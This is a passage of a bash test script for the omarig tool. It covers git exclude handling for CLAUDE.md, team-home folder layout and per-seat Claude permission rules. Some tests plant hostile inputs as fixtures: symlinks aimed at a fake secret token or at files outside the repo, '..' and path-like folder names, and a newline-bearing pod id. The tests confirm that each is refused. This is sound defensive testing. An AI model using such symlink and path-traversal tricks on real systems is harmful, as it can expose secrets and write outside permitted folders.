  expect_not "a pod id $bad_id: no traceback" 'Traceback'
  expect_not "a pod id $bad_id: no seat call" 'seat set-permissions' "$CALLS"
done
# A trailing newline is not a plain name: `$` alone would let it through.
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs"
python3 - "$WORK/home/rigs/rigs/example-team/rig.yaml" <<'PY'
import sys, yaml
p = sys.argv[1]
spec = yaml.safe_load(open(p))
spec["pods"][0]["id"] = "dev\n"
yaml.safe_dump(spec, open(p, "w"), sort_keys=False)
PY
h rigs-up
expect "a pod id with a trailing newline is refused" 'may use only letters, digits'
expect_not "a pod id with a trailing newline: no seat call" 'seat set-permissions' "$CALLS"
unset TEAM_STOPPED

echo "OpenRig's CLAUDE.md out of project commits (OMARIG-15)"
G="git -c user.name=t -c user.email=t@example.invalid -c init.defaultBranch=main"
rm -rf "$WORK/home/work" "$WORK/src" && mkdir -p "$WORK/home/work" "$WORK/src"
# A source repo to clone from, and one that versions its own CLAUDE.md.
$G init -q "$WORK/src/proj" && echo x >"$WORK/src/proj/README" && $G -C "$WORK/src/proj" add README && $G -C "$WORK/src/proj" commit -qm init
$G init -q "$WORK/src/own" && echo mine >"$WORK/src/own/CLAUDE.md" && $G -C "$WORK/src/own" add CLAUDE.md && $G -C "$WORK/src/own" commit -qm init
# An existing clone with the user's own exclude lines: a comment, a blank line, a CRLF line, no final newline.
$G clone -q "$WORK/src/proj" "$WORK/home/work/old"
printf '# my rules\n\n*.log\r\nbuild/' >"$WORK/home/work/old/.git/info/exclude"
cp "$WORK/home/work/old/.git/info/exclude" "$WORK/old-exclude"
$G -C "$WORK/home/work/old" config --list --local >"$WORK/old-config"
(cd "$WORK/home/work/old" && find . -path ./.git -prune -o -print | sort; git status --porcelain) >"$WORK/old-tree"
# One seat starts in a directory inside the empty repo: it gets its own line.
claude_team() {
  rm -rf "$WORK/home/rigs"
  cp -R "$REPO_ROOT/templates/team-rigs" "$WORK/home/rigs"
  old_cwds
  sed -i '0,/cwd: "[^"]*"/s//cwd: "~\/work\/fresh\/sub"/' "$WORK/home/rigs/rigs/example-team/rig.yaml"
  printf 'version: 1\nrepos:\n  - name: proj\n    url: %s\n  - name: fresh\n  - name: old\n  - name: own\n    url: %s\nrigs:\n  - name: team-a\n    spec: rigs/example-team/rig.yaml\n' \
    "$WORK/src/proj" "$WORK/src/own" >"$WORK/home/rigs/rigs.yaml"
}
claude_team
h rigs-up
# ex <repo>: the repo's .git/info/exclude.
ex() { cat "$WORK/home/work/$1/.git/info/exclude"; }
expect "new clone: /CLAUDE.md excluded" '^/CLAUDE\.md$' <(ex proj)
expect "new empty repo: /CLAUDE.md excluded" '^/CLAUDE\.md$' <(ex fresh)
expect "a seat's cwd inside a repo: its own line" '^/sub/CLAUDE\.md$' <(ex fresh)
expect_not "a cwd outside the repo adds nothing" 'example-project' <(ex fresh; ex proj)
expect "existing clone: /CLAUDE.md added" '^/CLAUDE\.md$' <(ex old)
expect "existing clone: the user's lines kept byte for byte, a newline before the new one" '^ok$' \
  <(cmp -s <(cat "$WORK/old-exclude"; printf '\n/CLAUDE.md\n') "$WORK/home/work/old/.git/info/exclude" && echo ok)
expect "existing clone: config unchanged" '^ok$' <($G -C "$WORK/home/work/old" config --list --local | cmp -s - "$WORK/old-config" && echo ok)
expect "existing clone: files and git status unchanged" '^ok$' \
  <((cd "$WORK/home/work/old" && find . -path ./.git -prune -o -print | sort; git status --porcelain) | cmp -s - "$WORK/old-tree" && echo ok)
expect "a repo that versions its own CLAUDE.md: says so" 'Note: ~/work/own versions its own CLAUDE\.md; left unchanged'
expect_not "a repo that versions its own CLAUDE.md: no line added" 'CLAUDE' <(ex own)
expect "the run goes on to the rig" 'rig up .*--name team-a --yes' "$CALLS"
# The checksums of the four exclude files.
sums() { for r in proj fresh old own; do sha256sum "$WORK/home/work/$r/.git/info/exclude" 2>/dev/null || echo "none $r"; done; }
sums >"$WORK/sums1"
h rigs-up
expect "second run: every exclude file byte-identical" '^ok$' <(sums | cmp -s - "$WORK/sums1" && echo ok)
expect_not "second run: nothing added" 'added to \.git/info/exclude'
# The user's own /CLAUDE.md line, with CRLF, is not duplicated.
printf '/CLAUDE.md\r\n' >"$WORK/home/work/proj/.git/info/exclude"
h rigs-up
expect "the user's own /CLAUDE.md line (CRLF): not added again" '^ok$' <(printf '/CLAUDE.md\r\n' | cmp -s - "$WORK/home/work/proj/.git/info/exclude" && echo ok)
echo "  failure paths: one line, rigs up goes on"
mkdir -p "$WORK/nogit" && ln -sf "$(command -v python3)" "$WORK/nogit/python3"
rm -f "$WORK/home/work/old/.git/info/exclude"
HPATH="$WORK/bin:$WORK/nogit" h rigs-up
expect "no git: one line" 'Note: ~/work/old: git not found, so \.git/info/exclude is not updated'
expect "no git: the rig still starts" 'rig up .*--name team-a --yes' "$CALLS"
expect_not "no git: no traceback" 'Traceback'
chmod 555 "$WORK/home/work/old/.git/info"
h rigs-up
expect "read-only .git/info: one line" "Note: ~/work/old: can't write \.git/info/exclude"
expect "read-only .git/info: the rig still starts" 'rig up .*--name team-a --yes' "$CALLS"
chmod 755 "$WORK/home/work/old/.git/info"
rm -rf "$WORK/home/work/fresh/.git/objects" "$WORK/home/work/fresh/.git/refs"
h rigs-up
expect "a broken repo: one line" 'Note: ~/work/fresh is not a usable git repository'
expect "a broken repo: the rig still starts" 'rig up .*--name team-a --yes' "$CALLS"
expect_not "failure paths: no traceback" 'Traceback'
rm -rf "$WORK/home/work" "$WORK/home/rigs"

echo "team home (OMARIG-26)"
# The rig stub reports example-team as running when EXAMPLE_RUNNING is set, as stopped when EXAMPLE_STOPPED is.
stub rig "echo \"rig \$*\" >> '$CALLS'
if [ \"\$1 \$2\" = 'ps --json' ]; then
  if [ -n \"\${EXAMPLE_RUNNING:-}\" ]; then echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"example-team\",\"status\":\"running\"}]'
  elif [ -n \"\${EXAMPLE_STOPPED:-}\" ]; then echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"example-team\",\"status\":\"stopped\"}]'
  else echo '[{\"name\":\"kernel\",\"status\":\"running\"}]'; fi
fi
exit 0"
RH=$(cd "$WORK/home" && pwd -P)
# th_team: the template as the team repo (team_home: ~/work), nothing made yet.
th_team() {
  rm -rf "$WORK/home/work" "$WORK/home/rigs" "$WORK/home/.local/state/omarig"
  cp -R "$REPO_ROOT/templates/team-rigs" "$WORK/home/rigs"
}
# no_layout_keys: drops team_home, repo_dirs and every seat_access from the team repo's rigs.yaml.
no_layout_keys() {
  python3 - "$WORK/home/rigs/rigs.yaml" <<'PY'
import sys, yaml
data = yaml.safe_load(open(sys.argv[1]))
data.pop("team_home", None)
data.pop("repo_dirs", None)
for rig in data.get("rigs") or []:
    rig.pop("seat_access", None)
yaml.safe_dump(data, open(sys.argv[1], "w"), sort_keys=False)
PY
}
# th_list: the team home's folders and files with their modes.
th_list() {
  (cd "$WORK/home/work" && find . -path '*/.git' -prune -o -printf '%p %m\n' | sort)
}
SPEC_STAGED="$WORK/home/.local/state/omarig/rigs/example-team/rigs/example-team/rig.yaml"
RULES_STAGED="$(dirname "$SPEC_STAGED")/omarig-team-rules.md"
RULES_SRC="$REPO_ROOT/templates/team-rigs/team-home/AGENTS.md"
# rig_startup: the rig-level startup files of the staged spec, as Python data.
rig_startup() {
  python3 -c 'import sys, yaml; print((yaml.safe_load(open(sys.argv[1])).get("startup") or {}).get("files"))' "$SPEC_STAGED"
}
# deny_rules: every Claude deny rule of the staged spec, one per line.
deny_rules() {
  python3 -c 'import sys, yaml; [print(r) for p in yaml.safe_load(open(sys.argv[1]))["pods"] for m in p["members"] for r in m["claude_permissions"]["deny"]]' "$SPEC_STAGED"
}
# member <seat> <python expression on m>: prints the expression for one member of the staged spec.
member() {
  python3 - "$SPEC_STAGED" "$1" "$2" <<'PY'
import sys, yaml
spec = yaml.safe_load(open(sys.argv[1]))
for pod in spec["pods"]:
    for m in pod["members"]:
        if f"{pod['id']}-{m['id']}" == sys.argv[2]:
            print(eval(sys.argv[3], {"m": m}))
PY
}
# set_members <spec> <python statement on m and seat>…: runs each statement for every member of a spec.
set_members() {
  python3 - "$@" <<'PY'
import sys, yaml
p = sys.argv[1]
spec = yaml.safe_load(open(p))
for pod in spec["pods"]:
    for m in pod["members"]:
        for stmt in sys.argv[2:]:
            exec(stmt, {"m": m, "seat": f"{pod['id']}-{m['id']}"})
yaml.safe_dump(spec, open(p, "w"), sort_keys=False)
PY
}
# set_manifest <python statement on data>: edits the team repo's rigs.yaml.
set_manifest() {
  python3 - "$WORK/home/rigs/rigs.yaml" "$1" <<'PY'
import sys, yaml
data = yaml.safe_load(open(sys.argv[1]))
exec(sys.argv[2], {"data": data})
yaml.safe_dump(data, open(sys.argv[1], "w"), sort_keys=False)
PY
}
th_team
h rigs-up
for d in . projects seats projects/example-project projects/example-project/repo projects/example-project/specs \
         projects/example-project/spikes projects/example-project/reviews seats/example-team seats/example-team/orch-lead seats/example-team/spec-req \
         seats/example-team/dev-impl seats/example-team/dev-review; do
  expect "folder $d: made, owner only" '^700$' <(stat -c %a "$WORK/home/work/$d" 2>&1)
done
expect "the repo is cloned into projects/<name>/repo" '^ok$' <([ -d "$WORK/home/work/projects/example-project/repo/.git" ] && echo ok)
expect "OMARIG-15 applies to that clone" '^/CLAUDE\.md$' "$WORK/home/work/projects/example-project/repo/.git/info/exclude"
expect "no ~/work/<name> clone besides it" '^ok$' <([ ! -e "$WORK/home/work/example-project" ] && echo ok)
expect "repo_dirs: only repo, specs, spikes and reviews in the project" '^repo reviews specs spikes$' <(find "$WORK/home/work/projects/example-project" -mindepth 1 -maxdepth 1 -printf '%f\n' | sort | paste -sd' ')
expect "the rules: a rig startup file of the staged spec, merged as guidance, required" \
  "^\[\{'path': 'omarig-team-rules.md', 'delivery_hint': 'guidance_merge', 'required': True\}\]\$" <(rig_startup)
expect "the rules: copied beside the staged spec, the team repo's text" '^ok$' <(cmp -s "$RULES_SRC" "$RULES_STAGED" && echo ok)
expect "the rules: the culture file stays (OpenRig delivers both)" '^culture_file: CULTURE\.md$' "$SPEC_STAGED"
expect "no team file in the team home (Codex wouldn't read it, Claude would get it twice)" '^ok$' \
  <([ ! -e "$WORK/home/work/AGENTS.md" ] && [ ! -e "$WORK/home/work/CLAUDE.md" ] && echo ok)
expect "the rules: every task names its project" 'queue item .* names its project' "$RULES_STAGED"
expect "the rules: read the project's instructions first" "read its own \`AGENTS.md\` and \`CLAUDE.md\`" "$RULES_STAGED"
expect "the rules: results only in the project's result folders" "Work results go only into the project's result folders" "$RULES_STAGED"
expect "the rules: a seat folder is throwaway" 'can be thrown away' "$RULES_STAGED"
expect_not "the template's culture, roles and rules name no project" 'example-project' \
  <(cat "$WORK/home/rigs/rigs/example-team/CULTURE.md" "$WORK/home/rigs/agents"/*/guidance/role.md "$RULES_SRC")
expect_not "the template's culture and rules name no result folder (repo_dirs is the team's)" 'specs|reviews/' \
  <(cat "$WORK/home/rigs/rigs/example-team/CULTURE.md" "$RULES_SRC")
expect "the lead names the project in every task" 'Every queue item you send names the project' "$WORK/home/rigs/agents/lead/guidance/role.md"
for seat in orch-lead spec-req dev-impl dev-review; do
  expect "$seat starts in its own seat folder" "^$RH/work/seats/example-team/$seat\$" <(member "$seat" 'm["cwd"]')
done
expect_not "the template's seats: no note about starting outside" 'start outside their team-home folder'
P="$RH/work/projects/example-project"
expect "dev-impl reads the repo, specs, spikes and reviews" '^4$' <(member dev-impl 'sum(r.startswith("Read(/") and "/example-project/" in r for r in m["claude_permissions"]["allow"])')
expect "dev-impl writes none of the others (denies)" '^3$' <(member dev-impl 'sum(r.startswith("Edit(/") for r in m["claude_permissions"]["deny"])')
expect "dev-impl writes spikes only" "^\['Edit\(/$P/spikes/\*\*\)'\]\$" <(member dev-impl '[r for r in m["claude_permissions"]["allow"] if r.startswith("Edit(")]')
expect "spec-req writes specs only" "^\['Edit\(/$P/specs/\*\*\)'\]\$" <(member spec-req '[r for r in m["claude_permissions"]["allow"] if r.startswith("Edit(")]')
expect "dev-review writes reviews only" "^\['Edit\(/$P/reviews/\*\*\)'\]\$" <(member dev-review '[r for r in m["claude_permissions"]["allow"] if r.startswith("Edit(")]')
expect "orch-lead reads only" '^\[\]$' <(member orch-lead '[r for r in m["claude_permissions"]["allow"] if r.startswith("Edit(")]')
for seat in orch-lead spec-req dev-review; do
  expect "$seat reads spikes and doesn't write it" '^True$' \
    <(member "$seat" 'f"Read(/'"$P"'/spikes/**)" in m["claude_permissions"]["allow"] and f"Edit(/'"$P"'/spikes/**)" in m["claude_permissions"]["deny"]')
done
NOTES_T="$(dirname "$SPEC_STAGED")/shared-dirs"
for seat in orch-lead spec-req dev-impl dev-review; do
  expect "$seat's note marks specs, spikes and reviews as folders the person reads (OMARIG-100)" '^3$' \
    <(grep -cE '^- ~/work/projects/example-project/(specs|spikes|reviews) \(.*; the person you work for reads this folder\)$' "$NOTES_T/$seat.md")
  expect "$seat's note doesn't mark the repo" '^- ~/work/projects/example-project/repo \(read only, do not write there\)$' "$NOTES_T/$seat.md"
  expect "$seat's note says where documents go" '^The folders marked "the person you work for reads this folder" are where your documents go' "$NOTES_T/$seat.md"
done
expect "the implementer role writes spikes" 'projects/<project>/spikes/<task>\.md' "$WORK/home/rigs/agents/implementer/guidance/role.md"
expect_not "the requirements role says nothing about spikes" 'spike' "$WORK/home/rigs/agents/requirements/guidance/role.md"
expect "the rules: results are written for the person to read" 'Your startup note marks the folders' "$RULES_STAGED"
expect "no seat gets the whole team home or another seat's folder" '^ok$' \
  <(grep -qE "(Read|Edit)\(/$RH/work/(\*\*|seats)" "$SPEC_STAGED" || echo ok)
expect "the team repo's spec is unchanged" '^ok$' <(cmp -s "$REPO_ROOT/templates/team-rigs/rigs/example-team/rig.yaml" "$WORK/home/rigs/rigs/example-team/rig.yaml" && echo ok)
th_list >"$WORK/th1"
h rigs-up
expect "second run: folders, modes and team files unchanged" '^ok$' <(th_list | cmp -s - "$WORK/th1" && echo ok)
expect_not "second run: nothing created or written" 'created .*folder|written from|updated from'
echo "  the team rules: kept current for an existing rig"
EXAMPLE_RUNNING=1 h rigs-up
expect_not "existing rig, same text: no note about the rules" 'team rules'
printf '\n6. One more rule.\n' >>"$WORK/home/rigs/team-home/AGENTS.md"
EXAMPLE_RUNNING=1 h rigs-up
expect "existing rig, changed text: the staged copy is updated" '^ok$' <(cmp -s "$WORK/home/rigs/team-home/AGENTS.md" "$RULES_STAGED" && echo ok)
expect "existing rig, changed text: said once" 'Note: example-team: the team rules are updated in the staged copy; its seats read them at their next start or restore'
printf '\n7. And another.\n' >>"$WORK/home/rigs/team-home/AGENTS.md"
EXAMPLE_STOPPED=1 h rigs-up
expect "stopped rig, changed text: the staged copy is updated before the restore" '^ok$' <(cmp -s "$WORK/home/rigs/team-home/AGENTS.md" "$RULES_STAGED" && echo ok)
expect "stopped rig, changed text: said" 'Note: example-team: the team rules are updated in the staged copy'
expect "stopped rig: restored with its conversations" 'rig up example-team --existing --yes' "$CALLS"
EXAMPLE_STOPPED=1 h rigs-up
expect_not "stopped rig, same text: no note about the rules" 'team rules'
expect "existing rig: the team repo's spec stays unchanged" '^ok$' <(cmp -s "$REPO_ROOT/templates/team-rigs/rigs/example-team/rig.yaml" "$WORK/home/rigs/rigs/example-team/rig.yaml" && echo ok)
# set_staged <python statement on d>: edits the staged spec, as a rig launched from it would have it.
set_staged() {
  python3 -c 'import sys, yaml; d = yaml.safe_load(open(sys.argv[1])); exec(sys.argv[2]); yaml.safe_dump(d, open(sys.argv[1], "w"), sort_keys=False)' "$SPEC_STAGED" "$1"
}
set_staged 'd.pop("startup")'
EXAMPLE_RUNNING=1 h rigs-up
expect "a rig launched without the rules: named with the way to get them" \
  'Note: example-team was launched without the team rules \(team-home/AGENTS\.md\); its seats get them when the rig is created again \(`omarig rig down example-team --delete`, then `omarig rigs up`'
expect_not "a rig launched without the rules: no rig call for it" 'rig (down|seat|handover)' "$CALLS"
EXAMPLE_RUNNING=1 h rigs-up
expect "a rig launched without the rules: named again at the next run" 'Note: example-team was launched without the team rules'
echo "  the team rules: never written through, optional"
th_team && ln -s "$WORK/elsewhere" "$WORK/home/rigs/rigs/example-team/omarig-team-rules.md"
h rigs-up
expect "a symlink at the rules' name in the team repo: replaced by the rules" '^ok$' <([ ! -L "$RULES_STAGED" ] && cmp -s "$RULES_SRC" "$RULES_STAGED" && echo ok)
expect "a symlink at the rules' name: nothing written through it" '^ok$' <([ ! -e "$WORK/elsewhere" ] && echo ok)
th_team && mkdir "$WORK/home/rigs/rigs/example-team/omarig-team-rules.md"
h rigs-up
expect "a folder at the rules' name: refused with the fix" 'the team repo has a folder named omarig-team-rules\.md beside its rig spec; .*Rename it'
expect_not "a folder at the rules' name: nothing started" '^rig up' "$CALLS"
th_team && rm "$WORK/home/rigs/team-home/AGENTS.md"
h rigs-up
expect "a team repo without team-home/AGENTS.md: no startup file added" '^None$' <(rig_startup)
expect "a team repo without team-home/AGENTS.md: the rig still starts" 'rig up .*--name example-team --yes' "$CALLS"
expect "a team repo without team-home/AGENTS.md: said, with the fix" 'Note: team_home is set, but the team repo has no team-home/AGENTS\.md: the seats get no team rules\. Add the file'
echo "  symlinks in the team repo: no secret in the rules, nothing written outside the staging folder (A27)"
STAGE_ROOT="$WORK/home/.local/state/omarig/rigs"
th_team && rm -rf "$WORK/elsewhere-dir" && mkdir -p "$WORK/elsewhere-dir"
echo 'OMARIG83-SECRET-VALUE' >"$WORK/elsewhere-dir/TOKEN"
ln -sf "$WORK/elsewhere-dir/TOKEN" "$WORK/home/rigs/team-home/AGENTS.md"
h rigs-up
expect "team-home/AGENTS.md, a symlink out of the repo: refused, naming the file" \
  'team repo.s team-home/AGENTS\.md leads out of the repo \(a symbolic link\?\) or is not a regular file'
expect_not "team-home/AGENTS.md out of the repo: its text is nowhere in the staging folder" 'OMARIG83-SECRET' \
  <(grep -rs OMARIG83-SECRET "$WORK/home/.local/state/omarig" || true)
expect_not "team-home/AGENTS.md out of the repo: nothing started" '^rig up' "$CALLS"
expect_not "team-home/AGENTS.md out of the repo: no team home folder made" '^ok$' <([ -e "$WORK/home/work/seats" ] && echo ok)
th_team && h rigs-up && cp "$RULES_STAGED" "$WORK/rules-before"
ln -sf "$WORK/elsewhere-dir/TOKEN" "$WORK/home/rigs/team-home/AGENTS.md"
EXAMPLE_RUNNING=1 h rigs-up
expect "existing rig, team-home/AGENTS.md out of the repo: refused" 'team-home/AGENTS\.md leads out of the repo'
expect "existing rig, team-home/AGENTS.md out of the repo: the staged rules unchanged" '^ok$' \
  <(cmp -s "$WORK/rules-before" "$RULES_STAGED" && echo ok)
th_team && rm "$WORK/home/rigs/team-home/AGENTS.md" && mkdir "$WORK/home/rigs/team-home/AGENTS.md"
h rigs-up
expect "team-home/AGENTS.md, a folder: refused" 'team-home/AGENTS\.md leads out of the repo \(a symbolic link\?\) or is not a regular file'
th_team && mv "$WORK/home/rigs/team-home/AGENTS.md" "$WORK/home/rigs/team-home/rules.md"
ln -s rules.md "$WORK/home/rigs/team-home/AGENTS.md"
h rigs-up
expect "team-home/AGENTS.md, a symlink inside the repo: its text is the rules" '^ok$' \
  <(cmp -s "$WORK/home/rigs/team-home/rules.md" "$RULES_STAGED" && echo ok)
th_team && rm -rf "$WORK/elsewhere-dir" && mv "$WORK/home/rigs/rigs/example-team" "$WORK/elsewhere-dir"
ln -s "$WORK/elsewhere-dir" "$WORK/home/rigs/rigs/example-team"
(cd "$WORK/elsewhere-dir" && find . -printf '%p %s\n' | sort) >"$WORK/elsewhere-dir-before"
h rigs-up
expect "rigs/<rig>, a symlinked folder out of the repo: refused, naming the spec and the link" \
  'rig example-team: its spec rigs/example-team/rig\.yaml is reached through a symbolic link \(rigs/example-team\); omarig writes beside the spec, so use the file and its folders themselves'
expect "rigs/<rig> out of the repo: nothing written there" '^ok$' \
  <((cd "$WORK/elsewhere-dir" && find . -printf '%p %s\n' | sort) | cmp -s - "$WORK/elsewhere-dir-before" && echo ok)
expect_not "rigs/<rig> out of the repo: nothing started" '^rig up' "$CALLS"
th_team && mkdir -p "$WORK/elsewhere-dir" && cp "$WORK/home/rigs/rigs/example-team/rig.yaml" "$WORK/elsewhere-dir/victim.yaml"
ln -sf "$WORK/elsewhere-dir/victim.yaml" "$WORK/home/rigs/rigs/example-team/rig.yaml"
h rigs-up
expect "the spec, a symlink out of the repo: refused" 'rig example-team: its spec rigs/example-team/rig\.yaml is reached through a symbolic link \(rigs/example-team/rig\.yaml\)'
expect "the spec out of the repo: its target unchanged" '^ok$' \
  <(cmp -s "$REPO_ROOT/templates/team-rigs/rigs/example-team/rig.yaml" "$WORK/elsewhere-dir/victim.yaml" && echo ok)
th_team && mv "$WORK/home/rigs/rigs/example-team/rig.yaml" "$WORK/home/rigs/rigs/example-team/team.yaml"
ln -s team.yaml "$WORK/home/rigs/rigs/example-team/rig.yaml"
h rigs-up
expect "the spec, a symlink inside the repo: refused" 'rig example-team: its spec rigs/example-team/rig\.yaml is reached through a symbolic link \(rigs/example-team/rig\.yaml\)'
expect "the spec, a symlink inside the repo: nothing staged" '^ok$' <([ ! -e "$STAGE_ROOT/example-team" ] && echo ok)
th_team && mv "$WORK/home/rigs/rigs/example-team" "$WORK/home/rigs/rigs/real-team"
ln -s "$WORK/home/rigs/rigs/real-team" "$WORK/home/rigs/rigs/example-team"
h rigs-up
expect "rigs/<rig>, an absolute symlink back into the repo: refused" 'rig example-team: its spec rigs/example-team/rig\.yaml is reached through a symbolic link \(rigs/example-team\)'
expect "rigs/<rig> back into the repo: the team repo's spec unchanged" '^ok$' \
  <(cmp -s "$REPO_ROOT/templates/team-rigs/rigs/example-team/rig.yaml" "$WORK/home/rigs/rigs/real-team/rig.yaml" && echo ok)
expect "rigs/<rig> back into the repo: no rules written into the team repo" '^ok$' \
  <([ ! -e "$WORK/home/rigs/rigs/real-team/omarig-team-rules.md" ] && echo ok)
th_team && mkdir -p "$WORK/home/rigs/rigs/second" && ln -s ../example-team/rig.yaml "$WORK/home/rigs/rigs/second/rig.yaml"
set_manifest 'data["rigs"].append({"name": "second-team", "spec": "rigs/second/rig.yaml"})'
h rigs-up
expect "two rigs, the second's spec a symlink: refused" 'rig second-team: its spec rigs/second/rig\.yaml is reached through a symbolic link'
expect_not "two rigs, the second's spec a symlink: the first isn't started either" '^rig up' "$CALLS"
expect "two rigs, the second's spec a symlink: nothing staged, no team home made" '^ok$' \
  <([ ! -e "$STAGE_ROOT" ] && [ ! -e "$WORK/home/work/seats" ] && echo ok)
th_team && h rigs-up && rm -rf "$WORK/elsewhere-dir" && mv "$(dirname "$SPEC_STAGED")" "$WORK/elsewhere-dir"
ln -s "$WORK/elsewhere-dir" "$(dirname "$SPEC_STAGED")"
(cd "$WORK/elsewhere-dir" && find . -printf '%p %s\n' | sort) >"$WORK/elsewhere-dir-before"
printf '\n6. One more rule.\n' >>"$WORK/home/rigs/team-home/AGENTS.md"
EXAMPLE_RUNNING=1 h rigs-up
expect "existing rig, its staged spec behind a symlink: refused" 'rig example-team: its spec rigs/example-team/rig\.yaml is reached through a symbolic link'
expect "existing rig, staged spec behind a symlink: nothing written there" '^ok$' \
  <((cd "$WORK/elsewhere-dir" && find . -printf '%p %s\n' | sort) | cmp -s - "$WORK/elsewhere-dir-before" && echo ok)
th_team && rm -rf "$WORK/elsewhere-dir" && mkdir -p "$WORK/elsewhere-dir"
ln -s "$WORK/elsewhere-dir" "$WORK/home/rigs/rigs/example-team/shared-dirs"
h rigs-up
expect "a symlink at the notes' name beside the spec: refused" \
  'rig example-team: there is a symbolic link named shared-dirs beside its staged spec, copied from the team repo; .*Rename it'
expect "a symlink at the notes' name: nothing written through it" '^ok$' <([ -z "$(ls -A "$WORK/elsewhere-dir")" ] && echo ok)
expect "a symlink at the notes' name: refused before the rules are copied" '^ok$' <([ ! -e "$RULES_STAGED" ] && echo ok)
th_team && mkdir "$WORK/home/rigs/rigs/example-team/shared-dirs"
ln -s "$WORK/elsewhere-dir/note.md" "$WORK/home/rigs/rigs/example-team/shared-dirs/dev-impl.md"
h rigs-up
expect "a symlink at a seat note's name: replaced by the note" '^ok$' \
  <(f="$(dirname "$SPEC_STAGED")/shared-dirs/dev-impl.md" && [ -f "$f" ] && [ ! -L "$f" ] && grep -q 'Setup note for dev-impl' "$f" && echo ok)
expect "a symlink at a seat note's name: nothing written through it" '^ok$' <([ -z "$(ls -A "$WORK/elsewhere-dir")" ] && echo ok)
rm -rf "$WORK/elsewhere-dir"
echo "  repo_dirs: the team's own folders"
th_team
set_manifest 'data["repo_dirs"] = ["drafts", "notes"]; [r.pop("seat_access") for r in data["rigs"]]'
h rigs-up
expect "other names: their folders, owner only" '^700 700$' <(stat -c %a "$WORK/home/work/projects/example-project/drafts" "$WORK/home/work/projects/example-project/notes" | paste -sd' ')
expect "other names: no specs or reviews" '^drafts notes repo$' <(find "$WORK/home/work/projects/example-project" -mindepth 1 -maxdepth 1 -printf '%f\n' | sort | paste -sd' ')
expect "other names: shared read-write with every seat" '^4$' <(grep -c "Edit(/$RH/work/projects/example-project/drafts/\*\*)" "$SPEC_STAGED")
expect "other names: the repo stays read-only for every seat" '^4$' <(deny_rules | grep -c "Edit(/$RH/work/projects/example-project/repo/\*\*)")
th_team
set_manifest 'data.pop("repo_dirs"); [r.pop("seat_access") for r in data["rigs"]]'
h rigs-up
expect "no repo_dirs: the project has only its repo" '^repo$' <(ls "$WORK/home/work/projects/example-project")
expect "no repo_dirs: only the repo is shared" '^ok$' <(grep -qE "/example-project/(specs|reviews)" "$SPEC_STAGED" || echo ok)
th_team
set_manifest 'data.pop("repo_dirs")'
h rigs-up
expect "no repo_dirs, the template's seat_access: refused, names repo_dirs" 'seat orch.lead, entry 2: the directory is not in the team.s vm_shared_dirs .*projects/<name>/repo and the folders in repo_dirs'
expect_not "no repo_dirs, the template's seat_access: nothing started" '^rig up' "$CALLS"
# bad_dirs <name> <python value> <pattern>: a bad repo_dirs is refused before any folder.
bad_dirs() {
  th_team
  set_manifest "data['repo_dirs'] = $2"
  h rigs-up
  expect "$1" "$3"
  expect_not "$1: no traceback" 'Traceback'
  expect_not "$1: nothing started" '^rig up' "$CALLS"
  expect "$1: nothing made" '^ok$' <([ ! -e "$WORK/home/work" ] && echo ok)
}
bad_dirs "repo_dirs: a text, not a list" "'specs'" 'rigs.yaml: `repo_dirs:` must be a list of folder names'
bad_dirs "repo_dirs: a path" "['specs/x']" 'rigs.yaml: repo_dirs: entry 1 must be a plain folder name'
bad_dirs "repo_dirs: .." "['specs', '..']" 'rigs.yaml: repo_dirs: entry 2 must be a plain folder name'
bad_dirs "repo_dirs: a dot folder" "['.hidden']" 'rigs.yaml: repo_dirs: entry 1 must be a plain folder name'
bad_dirs "repo_dirs: a number" "[7]" 'rigs.yaml: repo_dirs: entry 1 must be a plain folder name'
bad_dirs "repo_dirs: 65 characters" "['a' * 65]" 'rigs.yaml: repo_dirs: entry 1 must be a plain folder name'
bad_dirs "repo_dirs: repo" "['specs', 'repo']" 'rigs.yaml: repo_dirs: `repo` is the project.s checkout'
bad_dirs "repo_dirs: a duplicate" "['specs', 'reviews', 'specs']" 'rigs.yaml: repo_dirs: duplicate folder name: specs'
bad_dirs "repo_dirs: 17 folders" "[f'd{i}' for i in range(17)]" 'rigs.yaml: repo_dirs: at most 16 folders \(got 17\)'
th_team
no_layout_keys
set_manifest 'data["repo_dirs"] = ["specs"]'
old_cwds
h rigs-up
expect "repo_dirs without team_home: refused with the fix" 'rigs.yaml: `repo_dirs:` needs a team_home.*Add e\.g\. team_home: ~/work, or delete repo_dirs'
expect_not "repo_dirs without team_home: nothing started" '^rig up' "$CALLS"
echo "  old names of the folder keys (OMARIG-108)"
OLDN="$WORK/oldnames"
# old_new_run <old|new> <python statement>: the template with a shared directory and the statement,
# with the old key names or the new ones; runs rigs up and keeps what it made in $OLDN/<old|new>.
old_new_run() {
  th_team
  set_manifest "data['vm_shared_dirs'] = [{'path': '~/work/team-notes', 'access': 'read'}]; $2"
  [ "$1" = old ] && set_manifest 'data["shared_dirs"] = data.pop("vm_shared_dirs"); data["project_dirs"] = data.pop("repo_dirs")
for r in data["rigs"]:
    if "seat_access" in r: r["seat_shared_dirs"] = r.pop("seat_access")
    if "repo_dirs" in r: r["project_dirs"] = r.pop("repo_dirs")'
  h rigs-up
  mkdir -p "$OLDN/$1"
  cp "$OUT" "$OLDN/$1/out"
  cp "$SPEC_STAGED" "$OLDN/$1/spec"
  th_list >"$OLDN/$1/tree"
  grep -E '^rig ' "$CALLS" >"$OLDN/$1/calls"
}
for variant in "top level" "a rig's own repo_dirs"; do
  stmt=''
  [ "$variant" = "top level" ] || stmt='data["rigs"][0]["repo_dirs"] = ["specs", "spikes", "reviews", "drafts"]'
  old_new_run new "$stmt"
  old_new_run old "$stmt"
  expect "old names, $variant: rigs up succeeds" '^exit=0$' "$OLDN/old/out"
  same_out "old names, $variant: the same output as the new names" "$OLDN/new/out" "$OLDN/old/out"
  same_out "old names, $variant: the same staged spec (permissions, notes)" "$OLDN/new/spec" "$OLDN/old/spec"
  same_out "old names, $variant: the same folders" "$OLDN/new/tree" "$OLDN/old/tree"
  same_out "old names, $variant: the same rig calls" "$OLDN/new/calls" "$OLDN/old/calls"
done
expect "old names, a rig's own repo_dirs: its folder is made" '^700$' <(stat -c %a "$WORK/home/work/projects/example-project/drafts" 2>&1)
# both_names <name> <python statement> <pattern>: both names at one place stop before anything.
both_names() {
  th_team
  set_manifest "data['vm_shared_dirs'] = [{'path': '~/work/team-notes'}]; $2"
  h rigs-up
  expect "$1: refused, names both" "$3"
  expect "$1: exit 1" '^exit=1$'
